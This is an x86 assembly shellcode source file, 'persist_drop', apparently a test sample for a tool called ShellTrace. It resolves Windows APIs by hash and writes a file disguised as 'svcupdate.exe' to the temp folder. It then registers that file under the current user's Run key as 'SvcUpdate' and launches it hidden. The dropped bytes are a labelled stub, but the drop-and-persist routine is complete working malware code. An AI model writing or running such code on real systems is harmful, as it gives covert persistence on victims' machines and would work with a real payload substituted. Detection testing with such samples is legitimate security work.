; persist_drop: drops a file to %TEMP%, adds a Run key pointing at it,
; and launches it. APIs come from hashed LoadLibraryA/GetProcAddress.
bits 32
%define LoadLibraryA   [ebp-0x04]
%define GetProcAddress [ebp-0x08]
%define path           ebp-0x200

%macro RESOLVE 2
    push %2
    call find_api
    mov %1, eax
%endmacro

%macro GPA 3
    call %%after
    db %3, 0
%%after:
    push %2
    call GetProcAddress
    mov %1, eax
%endmacro

start:
    cld
    mov ebp, esp
    sub esp, 0x300
    RESOLVE LoadLibraryA, HASH_LOADLIBRARYA
    RESOLVE GetProcAddress, HASH_GETPROCADDRESS
    call .k32
    db "kernel32.dll", 0
.k32:
    call LoadLibraryA
    mov ebx, eax
    GPA [ebp-0x10], ebx, "GetTempPathA"
    GPA [ebp-0x14], ebx, "lstrcatA"
    GPA [ebp-0x18], ebx, "CreateFileA"
    GPA [ebp-0x1C], ebx, "WriteFile"
    GPA [ebp-0x20], ebx, "CloseHandle"
    GPA [ebp-0x24], ebx, "WinExec"
    GPA [ebp-0x28], ebx, "ExitProcess"
    GPA [ebp-0x2C], ebx, "lstrlenA"
    call .adv
    db "advapi32.dll", 0
.adv:
    call LoadLibraryA
    mov ebx, eax
    GPA [ebp-0x30], ebx, "RegCreateKeyExA"
    GPA [ebp-0x34], ebx, "RegSetValueExA"
    GPA [ebp-0x38], ebx, "RegCloseKey"

    lea edi, [path]
    push edi
    push 260
    call [ebp-0x10]             ; GetTempPathA(260, path)
    call .fname
    db "svcupdate.exe", 0
.fname:
    push edi
    call [ebp-0x14]             ; lstrcatA(path, "svcupdate.exe")

    push 0
    push 0x80
    push 2                      ; CREATE_ALWAYS
    push 0
    push 0
    push 0x40000000             ; GENERIC_WRITE
    push edi
    call [ebp-0x18]             ; CreateFileA
    mov esi, eax
    call .payload
.pdata:
    db "MZ", 0x90, 0, "ShellTrace test payload - not a real executable", 0
.payload:
    pop ecx
    push 0
    lea eax, [ebp-0x40]
    push eax
    push .payload - .pdata
    push ecx
    push esi
    call [ebp-0x1C]             ; WriteFile
    push esi
    call [ebp-0x20]             ; CloseHandle

    lea eax, [ebp-0x44]
    push 0
    push eax
    push 0
    push 0x20006                ; KEY_WRITE
    push 0
    push 0
    push 0
    call .runkey
    db "Software\Microsoft\Windows\CurrentVersion\Run", 0
.runkey:
    push 0x80000001             ; HKEY_CURRENT_USER
    call [ebp-0x30]             ; RegCreateKeyExA
    push edi
    call [ebp-0x2C]             ; lstrlenA(path)
    inc eax
    push eax
    push edi
    push 1                      ; REG_SZ
    push 0
    call .vname
    db "SvcUpdate", 0
.vname:
    push dword [ebp-0x44]
    call [ebp-0x34]             ; RegSetValueExA
    push dword [ebp-0x44]
    call [ebp-0x38]             ; RegCloseKey

    push 0
    push edi
    call [ebp-0x24]             ; WinExec(path, SW_HIDE)
    push 0
    call [ebp-0x28]             ; ExitProcess(0)
%include "inc/resolve.inc"
